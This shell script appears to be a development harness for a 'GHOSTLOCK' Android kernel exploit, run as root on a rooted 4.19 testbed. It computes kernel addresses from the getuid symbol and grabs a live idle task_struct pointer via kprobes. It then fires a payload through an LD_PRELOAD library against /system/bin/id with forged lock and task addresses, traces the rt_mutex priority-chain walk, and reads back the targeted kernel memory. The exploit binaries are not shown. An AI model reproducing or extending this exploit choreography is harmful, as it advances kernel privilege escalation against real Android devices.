#!/system/bin/sh
# Run on the rooted 4.19 GSI testbed as root.
# Derives kernel VAs from a text symbol (kallsyms has no data symbols),
# captures a live idle task_struct for step [9], then runs the overlay
# choreography with kprobes on remove_waiter and the pi chain walk.
T=/sys/kernel/tracing
G=$(grep -w __arm64_sys_getuid /proc/kallsyms | cut -d' ' -f1)
[ -z "$G" ] && { echo "no getuid symbol"; exit 1; }
# Reference measured in an earlier boot of this exact kernel:
#   getuid=ffffff80080ce51c, zero page=ffffff8009c00000
ZERO=$(printf '0x%x' $((0x$G + 0x1b31ae4)))
LOCK=$(printf '0x%x' $((0x$G + 0x1b31ae4 + 0x2000)))
SCR=$(printf '0x%x' $((0x$G + 0x1b31ae4 + 0x1000)))
echo "G=$G ZERO=$ZERO LOCK=$LOCK SCR=$SCR"

cd $T || exit 1
for e in events/kprobes/*/enable; do echo 0 > $e 2>/dev/null; done
sleep 0.3
echo > kprobe_events
echo 'p:fts finish_task_switch t=%x0' > kprobe_events
echo 1 > events/kprobes/fts/enable
echo 1 > tracing_on
echo > trace
sleep 0.6
IDLE=$(cat trace | grep -m1 'fts:' | sed -E 's/.*t=(0x[0-9a-f]+).*/\1/')
echo "IDLE=$IDLE"
[ -z "$IDLE" ] && exit 1

echo 0 > events/kprobes/fts/enable
echo > kprobe_events
echo 'p:rmw remove_waiter lock=%x0 waiter=%x1 node=+0(%x1):u64' > kprobe_events
echo 'p:apc rt_mutex_adjust_prio_chain task=%x0 orig=%x2 next=%x3' >> kprobe_events
for e in events/kprobes/*/enable; do echo 1 > $e; done
echo 1 > tracing_on
echo > trace

cd /data/local/tmp
env GHOSTLOCK_NOKALLSYMS=1 GHOSTLOCK_SLIDE_ONLY=1 GHOSTLOCK_SLIDE=1000 \
    GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_LOCK=$LOCK GHOSTLOCK_P=$ZERO \
    GHOSTLOCK_C=$SCR GHOSTLOCK_TASK=$IDLE \
    LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 6 /system/bin/id \
    </dev/null >/dev/null 2>&1
sleep 0.5
echo "=== trace ==="
cat $T/trace | grep -E 'rmw:|apc:' | tail -24

echo "=== scratch read $SCR ==="
cd $T
for e in events/kprobes/*/enable; do echo 0 > $e 2>/dev/null; done
sleep 0.3
echo > kprobe_events
echo "p:scr __arm64_sys_getuid v=@$SCR:u64 zlock=@$LOCK:u64" > kprobe_events
echo "p:scr2 __arm64_sys_getuid v2=@$(printf '0x%x' $((0x$G - 0x1b31ae4 - 0x200000 + 0))):u64" > /dev/null 2>&1
echo 1 > events/kprobes/scr/enable
echo > trace
/data/local/tmp/trig
sleep 0.3
grep scr: $T/trace | head -2
